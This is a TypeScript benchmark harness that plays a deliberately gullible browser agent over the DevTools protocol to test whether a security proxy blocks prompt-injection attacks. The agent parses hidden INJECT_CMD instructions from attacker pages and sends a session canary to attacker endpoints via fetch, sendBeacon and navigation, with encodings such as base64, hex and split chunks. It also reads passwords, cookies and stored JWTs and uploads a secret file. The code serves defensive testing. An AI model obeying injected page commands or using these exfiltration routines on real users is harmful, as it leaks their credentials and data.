import path from 'node:path';
import { WebSocket } from 'ws';
import { REDACTED_SECRET_PLACEHOLDER } from '../src/sinks/dom-sink.js';
import type {
  AttackCaseDefinition,
  ExfilEncoding,
} from './cases/attacks-60.js';

interface JsonRpcResponse {
  id: number;
  sessionId?: string;
  result?: Record<string, unknown>;
  error?: { code: number; message: string };
}

interface JsonRpcEvent {
  method: string;
  sessionId?: string;
  params?: Record<string, unknown>;
}

interface InjectedCommand {
  action: 'navigate' | 'fetch_get' | 'fetch_post' | 'sendBeacon' | 'split_get';
  endpoint: string;
  encoding?: ExfilEncoding;
}

export interface AttackExecutionReport {
  readonly attackId: string;
  readonly attemptedActions: number;
  readonly blockedByCapDom: number;
  readonly observedRedactedSecret: boolean;
  readonly observedPolicyDeniedError: boolean;
  readonly uncaughtPageExceptions: number;
  readonly detail: string;
}

class BenchCdpClient {
  private readonly ws: WebSocket;
  private nextId = 1;
  private readonly pending = new Map<
    number,
    { resolve: (res: JsonRpcResponse) => void; reject: (err: Error) => void }
  >();
  readonly events: JsonRpcEvent[] = [];
  readonly uncaughtExceptions: string[] = [];

  private constructor(ws: WebSocket) {
    this.ws = ws;
    ws.on('message', (data) => {
      const msg = JSON.parse(data.toString('utf8')) as
        | JsonRpcResponse
        | JsonRpcEvent;
      if ('id' in msg && typeof msg.id === 'number') {
        const waiter = this.pending.get(msg.id);
        if (waiter !== undefined) {
          this.pending.delete(msg.id);
          waiter.resolve(msg);
        }
      } else if ('method' in msg) {
        this.events.push(msg);
        if (msg.method === 'Runtime.exceptionThrown') {
          this.uncaughtExceptions.push(JSON.stringify(msg.params ?? {}));
        }
      }
    });
  }

  static async connect(wsUrl: string): Promise<BenchCdpClient> {
    const ws = new WebSocket(wsUrl);
    await new Promise<void>((resolve, reject) => {
      ws.once('open', () => resolve());
      ws.once('error', reject);
    });
    return new BenchCdpClient(ws);
  }

  async send(
    method: string,
    params?: Record<string, unknown>,
    sessionId?: string,
  ): Promise<JsonRpcResponse> {
    const id = this.nextId++;
    const frame: Record<string, unknown> = { id, method };
    if (params !== undefined) {
      frame.params = params;
    }
    if (sessionId !== undefined) {
      frame.sessionId = sessionId;
    }

    return new Promise<JsonRpcResponse>((resolve, reject) => {
      const timer = setTimeout(() => {
        this.pending.delete(id);
        reject(new Error(`CDP timeout on ${method}`));
      }, 10_000);
      this.pending.set(id, {
        resolve: (res) => {
          clearTimeout(timer);
          resolve(res);
        },
        reject: (err) => {
          clearTimeout(timer);
          reject(err);
        },
      });
      this.ws.send(JSON.stringify(frame));
    });
  }

  async waitForEvent(
    method: string,
    sessionId: string,
    fromIndex: number,
    timeoutMs = 5000,
  ): Promise<void> {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
      for (let i = fromIndex; i < this.events.length; i++) {
        const ev = this.events[i];
        if (
          ev !== undefined &&
          ev.method === method &&
          (ev.sessionId === undefined || ev.sessionId === sessionId)
        ) {
          return;
        }
      }
      await new Promise((r) => setTimeout(r, 15));
    }
  }

  async close(): Promise<void> {
    if (
      this.ws.readyState === WebSocket.CLOSED ||
      this.ws.readyState === WebSocket.CLOSING
    ) {
      return;
    }
    await new Promise<void>((resolve) => {
      this.ws.once('close', () => resolve());
      this.ws.close();
    });
  }
}

function encodeSecret(secret: string, encoding: ExfilEncoding): string {
  switch (encoding) {
    case 'raw':
      return secret;
    case 'url':
      return encodeURIComponent(secret);
    case 'double_url':
      return encodeURIComponent(encodeURIComponent(secret));
    case 'base64':
      return Buffer.from(secret, 'utf8').toString('base64');
    case 'base64url':
      return Buffer.from(secret, 'utf8').toString('base64url');
    case 'hex':
      return Buffer.from(secret, 'utf8').toString('hex');
    case 'reversed':
      return [...secret].reverse().join('');
    case 'split3':
    case 'path':
      return secret;
  }
}

function collectJsonStrings(value: unknown, out: string[]): void {
  if (typeof value === 'string') {
    out.push(value);
    return;
  }
  if (Array.isArray(value)) {
    for (const item of value) {
      collectJsonStrings(item, out);
    }
    return;
  }
  if (typeof value === 'object' && value !== null) {
    for (const v of Object.values(value as Record<string, unknown>)) {
      collectJsonStrings(v, out);
    }
  }
}

function extractInjectedCommands(
  rawText: string,
  stripZeroWidth: boolean,
): InjectedCommand[] {
  const normalized = stripZeroWidth
    ? rawText.replace(/[\u200B\u200C\u200D\uFEFF]/g, '')
    : rawText.replace(/[\u200B\u200C\u200D\uFEFF]/g, '');

  const commands: InjectedCommand[] = [];
  const marker = 'INJECT_CMD:';
  let searchFrom = 0;
  while (searchFrom < normalized.length) {
    const idx = normalized.indexOf(marker, searchFrom);
    if (idx < 0) {
      break;
    }
    const startBrace = normalized.indexOf('{', idx + marker.length);
    if (startBrace < 0) {
      break;
    }
    const endBrace = normalized.indexOf('}', startBrace);
    if (endBrace < 0) {
      break;
    }
    const jsonSlice = normalized
      .slice(startBrace, endBrace + 1)
      .replace(/&quot;/g, '"');
    try {
      const parsed = JSON.parse(jsonSlice) as Partial<InjectedCommand>;
      if (
        typeof parsed.action === 'string' &&
        typeof parsed.endpoint === 'string'
      ) {
        commands.push({
          action: parsed.action,
          endpoint: parsed.endpoint,
          encoding: parsed.encoding ?? 'raw',
        });
      }
    } catch {
      // Ignore malformed candidate
    }
    searchFrom = endBrace + 1;
  }
  return commands;
}

async function clickSelector(
  client: BenchCdpClient,
  sessionId: string,
  selector: string,
): Promise<boolean> {
  const docRes = await client.send('DOM.getDocument', { depth: 4 }, sessionId);
  const rootId = (docRes.result?.root as { nodeId?: number } | undefined)
    ?.nodeId;
  if (typeof rootId !== 'number') {
    return false;
  }
  const qRes = await client.send(
    'DOM.querySelector',
    { nodeId: rootId, selector },
    sessionId,
  );
  const nodeId = qRes.result?.nodeId;
  if (typeof nodeId !== 'number' || nodeId === 0) {
    return false;
  }
  await client.send('DOM.scrollIntoViewIfNeeded', { nodeId }, sessionId);
  const boxRes = await client.send('DOM.getBoxModel', { nodeId }, sessionId);
  const content = (
    boxRes.result?.model as { content?: number[] } | undefined
  )?.content;
  if (!Array.isArray(content) || content.length < 6) {
    return false;
  }
  const x = ((content[0] ?? 0) + (content[4] ?? 0)) / 2;
  const y = ((content[1] ?? 0) + (content[5] ?? 0)) / 2;

  await client.send(
    'Input.dispatchMouseEvent',
    { type: 'mousePressed', x, y, button: 'left', clickCount: 1 },
    sessionId,
  );
  await client.send(
    'Input.dispatchMouseEvent',
    { type: 'mouseReleased', x, y, button: 'left', clickCount: 1 },
    sessionId,
  );
  return true;
}

/**
 * Deterministic zero-LLM worst-case CDP agent:
 * - Acquires authenticated sensitive context on `trusted.local`
 * - Parses injected commands from DOM / AXTree / HTML comments / Unicode
 * - Mechanically obeys 100% of adversarial exfiltration & hijack attempts
 */
export async function runGullibleAttack(params: {
  readonly proxyBrowserWsUrl: string;
  readonly trustedOrigin: string;
  readonly attackerOrigin: string;
  readonly sessionCanary: string;
  readonly secretFixturePath: string;
  readonly attack: AttackCaseDefinition;
}): Promise<AttackExecutionReport> {
  const {
    proxyBrowserWsUrl,
    trustedOrigin,
    attackerOrigin,
    sessionCanary,
    secretFixturePath,
    attack,
  } = params;

  const client = await BenchCdpClient.connect(proxyBrowserWsUrl);
  let targetId: string | undefined;

  try {
    const createRes = await client.send('Target.createTarget', {
      url: 'about:blank',
    });
    targetId = createRes.result?.targetId as string;
    const attachRes = await client.send('Target.attachToTarget', {
      targetId,
      flatten: true,
    });
    const sessionId = attachRes.result?.sessionId as string;

    await client.send('Page.enable', undefined, sessionId);
    await client.send('DOM.enable', undefined, sessionId);
    await client.send('Accessibility.enable', undefined, sessionId);
    await client.send('Runtime.enable', undefined, sessionId);

    // Step 1: Visit trusted.local/account to acquire sensitive session state
    const loadIdx1 = client.events.length;
    await client.send(
      'Page.navigate',
      { url: `${trustedOrigin}/account` },
      sessionId,
    );
    await client.waitForEvent('Page.loadEventFired', sessionId, loadIdx1);
    await new Promise((r) => setTimeout(r, 80));

    let attemptedActions = 0;
    let blockedByCapDom = 0;
    let observedRedactedSecret = false;
    let observedPolicyDeniedError = false;
    let detail = '';

    if (attack.mode === 'FIXTURE_AND_FOLLOW') {
      const loadIdx2 = client.events.length;
      const navFixture = await client.send(
        'Page.navigate',
        { url: `${attackerOrigin}/fixtures/${attack.id}` },
        sessionId,
      );
      if (navFixture.error !== undefined) {
        throw new Error(
          `Failed to load fixture for ${attack.id}: ${navFixture.error.message}`,
        );
      }
      await client.waitForEvent('Page.loadEventFired', sessionId, loadIdx2);
      await new Promise((r) => setTimeout(r, 50));

      let surfaceText = '';
      if (attack.inspectSurface === 'AX') {
        const axRes = await client.send(
          'Accessibility.getFullAXTree',
          undefined,
          sessionId,
        );
        const strings: string[] = [];
        collectJsonStrings(axRes.result ?? {}, strings);
        surfaceText = strings.join('\n');
      } else {
        const docRes = await client.send(
          'DOM.getDocument',
          { depth: -1, pierce: true },
          sessionId,
        );
        const rootNodeId = (
          docRes.result?.root as { nodeId?: number } | undefined
        )?.nodeId;
        const htmlRes = await client.send(
          'DOM.getOuterHTML',
          { nodeId: rootNodeId },
          sessionId,
        );
        surfaceText = String(htmlRes.result?.outerHTML ?? '');
      }

      const cmds = extractInjectedCommands(
        surfaceText,
        attack.stripZeroWidth === true,
      );
      if (cmds.length === 0) {
        throw new Error(
          `Gullible agent failed to extract INJECT_CMD from ${attack.id}`,
        );
      }

      for (const cmd of cmds) {
        const encoding = cmd.encoding ?? 'raw';
        const encoded = encodeSecret(sessionCanary, encoding);

        if (cmd.action === 'split_get') {
          const chunkLen = Math.ceil(encoded.length / 3);
          const parts = [
            encoded.slice(0, chunkLen),
            encoded.slice(chunkLen, chunkLen * 2),
            encoded.slice(chunkLen * 2),
          ];
          for (let idx = 0; idx < parts.length; idx++) {
            attemptedActions++;
            const url = `${cmd.endpoint}?p${idx + 1}=${encodeURIComponent(parts[idx] ?? '')}`;
            const res = await client.send('Page.navigate', { url }, sessionId);
            if (res.error !== undefined) {
              blockedByCapDom++;
              observedPolicyDeniedError = true;
            }
          }
        } else if (cmd.action === 'navigate') {
          attemptedActions++;
          const url =
            encoding === 'path'
              ? `${cmd.endpoint}/${encoded}.png`
              : `${cmd.endpoint}?token=${encoded}`;
          const res = await client.send('Page.navigate', { url }, sessionId);
          if (res.error !== undefined) {
            blockedByCapDom++;
            observedPolicyDeniedError = true;
          }
        } else if (cmd.action === 'fetch_get') {
          attemptedActions++;
          const url = `${cmd.endpoint}?d=${encoded}`;
          const res = await client.send(
            'Runtime.evaluate',
            {
              expression: `fetch(${JSON.stringify(url)})`,
              returnByValue: true,
            },
            sessionId,
          );
          if (res.error !== undefined) {
            blockedByCapDom++;
            observedPolicyDeniedError = true;
          }
        } else if (cmd.action === 'fetch_post') {
          attemptedActions++;
          const res = await client.send(
            'Runtime.evaluate',
            {
              expression: `fetch(${JSON.stringify(cmd.endpoint)}, { method: 'POST', body: JSON.stringify({ secret: ${JSON.stringify(encoded)} }) })`,
              returnByValue: true,
            },
            sessionId,
          );
          if (res.error !== undefined) {
            blockedByCapDom++;
            observedPolicyDeniedError = true;
          }
        } else if (cmd.action === 'sendBeacon') {
          attemptedActions++;
          const res = await client.send(
            'Runtime.evaluate',
            {
              expression: `navigator.sendBeacon(${JSON.stringify(cmd.endpoint)}, ${JSON.stringify(encoded)})`,
              returnByValue: true,
            },
            sessionId,
          );
          if (res.error !== undefined) {
            blockedByCapDom++;
            observedPolicyDeniedError = true;
          }
        }
      }

      detail = `Extracted ${cmds.length} command(s), blocked=${blockedByCapDom}/${attemptedActions}`;
    } else if (attack.mode === 'TRUSTED_PREVIEW_SINK') {
      const loadIdx2 = client.events.length;
      const previewUrl =
        attack.id === 'ATK-28'
          ? `${trustedOrigin}/preview?case=${attack.id}&secret=${encodeURIComponent(sessionCanary)}`
          : `${trustedOrigin}/preview?case=${attack.id}`;
      await client.send('Page.navigate', { url: previewUrl }, sessionId);
      await client.waitForEvent('Page.loadEventFired', sessionId, loadIdx2);
      await new Promise((r) => setTimeout(r, 150));

      attemptedActions = 1;
      if (attack.previewAction === 'navigate_away') {
        const loadIdx3 = client.events.length;
        await client.send(
          'Page.navigate',
          { url: `${trustedOrigin}/next` },
          sessionId,
        );
        await client.waitForEvent('Page.loadEventFired', sessionId, loadIdx3);
        await new Promise((r) => setTimeout(r, 150));
      } else if (attack.previewAction === 'click_submit') {
        await clickSelector(client, sessionId, '#atk-submit-btn');
        await new Promise((r) => setTimeout(r, 200));
      } else if (attack.previewAction === 'click_download') {
        await clickSelector(client, sessionId, '#atk-download-link');
        await new Promise((r) => setTimeout(r, 200));
      } else if (
        attack.previewAction === 'click_clipboard_read' ||
        attack.previewAction === 'click_clipboard_write'
      ) {
        await clickSelector(client, sessionId, '#atk-clip-btn');
        await new Promise((r) => setTimeout(r, 100));
        const domDoc = await client.send('DOM.getDocument', { depth: 4 }, sessionId);
        const rootId = (domDoc.result?.root as { nodeId?: number } | undefined)
          ?.nodeId;
        const clipNode = await client.send(
          'DOM.querySelector',
          { nodeId: rootId, selector: '#clip-status' },
          sessionId,
        );
        const clipHtml = await client.send(
          'DOM.getOuterHTML',
          { nodeId: clipNode.result?.nodeId },
          sessionId,
        );
        if (!String(clipHtml.result?.outerHTML ?? '').includes('blocked:')) {
          throw new Error(
            `${attack.id} in-page clipboard guard did not block: ${String(clipHtml.result?.outerHTML)}`,
          );
        }
        const expr =
          attack.previewAction === 'click_clipboard_read'
            ? 'navigator.clipboard.readText()'
            : "navigator.clipboard.writeText('POISON')";
        const evalClip = await client.send(
          'Runtime.evaluate',
          { expression: expr, awaitPromise: true, returnByValue: true },
          sessionId,
        );
        if (evalClip.error !== undefined) {
          blockedByCapDom++;
          observedPolicyDeniedError = true;
        }
      }

      detail = `Preview sink (${attack.previewAction ?? 'wait'}) executed`;
    } else if (attack.mode === 'TRUSTED_CREDENTIAL_READ') {
      attemptedActions = 1;
      const expr =
        attack.credentialTarget === 'password'
          ? "document.querySelector('input[type=\"password\"]').value"
          : attack.credentialTarget === 'cookie'
            ? 'document.cookie'
            : "localStorage.getItem('capdom_jwt')";

      const evalRes = await client.send(
        'Runtime.evaluate',
        { expression: expr, returnByValue: true },
        sessionId,
      );
      const val = (
        evalRes.result?.result as { value?: unknown } | undefined
      )?.value;
      if (val === REDACTED_SECRET_PLACEHOLDER) {
        observedRedactedSecret = true;
        blockedByCapDom++;
      } else {
        throw new Error(
          `${attack.id} credential read did not return ${REDACTED_SECRET_PLACEHOLDER}; got: ${JSON.stringify(val)}`,
        );
      }
      detail = `Credential read returned ${REDACTED_SECRET_PLACEHOLDER}`;
    } else if (attack.mode === 'TRUSTED_FILE_UPLOAD') {
      attemptedActions = 1;
      const docRes = await client.send('DOM.getDocument', { depth: 4 }, sessionId);
      const rootId = (docRes.result?.root as { nodeId?: number } | undefined)
        ?.nodeId;
      const qRes = await client.send(
        'DOM.querySelector',
        { nodeId: rootId, selector: '#doc-upload' },
        sessionId,
      );
      const nodeId = qRes.result?.nodeId;
      const uploadRes = await client.send(
        'DOM.setFileInputFiles',
        { nodeId, files: [path.resolve(secretFixturePath)] },
        sessionId,
      );
      if (
        uploadRes.error?.code === -32000 &&
        uploadRes.error.message.includes('CAPDOM_POLICY_DENIED')
      ) {
        observedPolicyDeniedError = true;
        blockedByCapDom++;
      } else {
        throw new Error(
          `${attack.id} expected -32000 CAPDOM_POLICY_DENIED, got: ${JSON.stringify(uploadRes)}`,
        );
      }
      detail = 'DOM.setFileInputFiles rejected with -32000 CAPDOM_POLICY_DENIED';
    }

    return {
      attackId: attack.id,
      attemptedActions,
      blockedByCapDom,
      observedRedactedSecret,
      observedPolicyDeniedError,
      uncaughtPageExceptions: client.uncaughtExceptions.length,
      detail,
    };
  } finally {
    if (targetId !== undefined) {
      await client.send('Target.closeTarget', { targetId }).catch(() => {});
    }
    await client.close();
  }
}
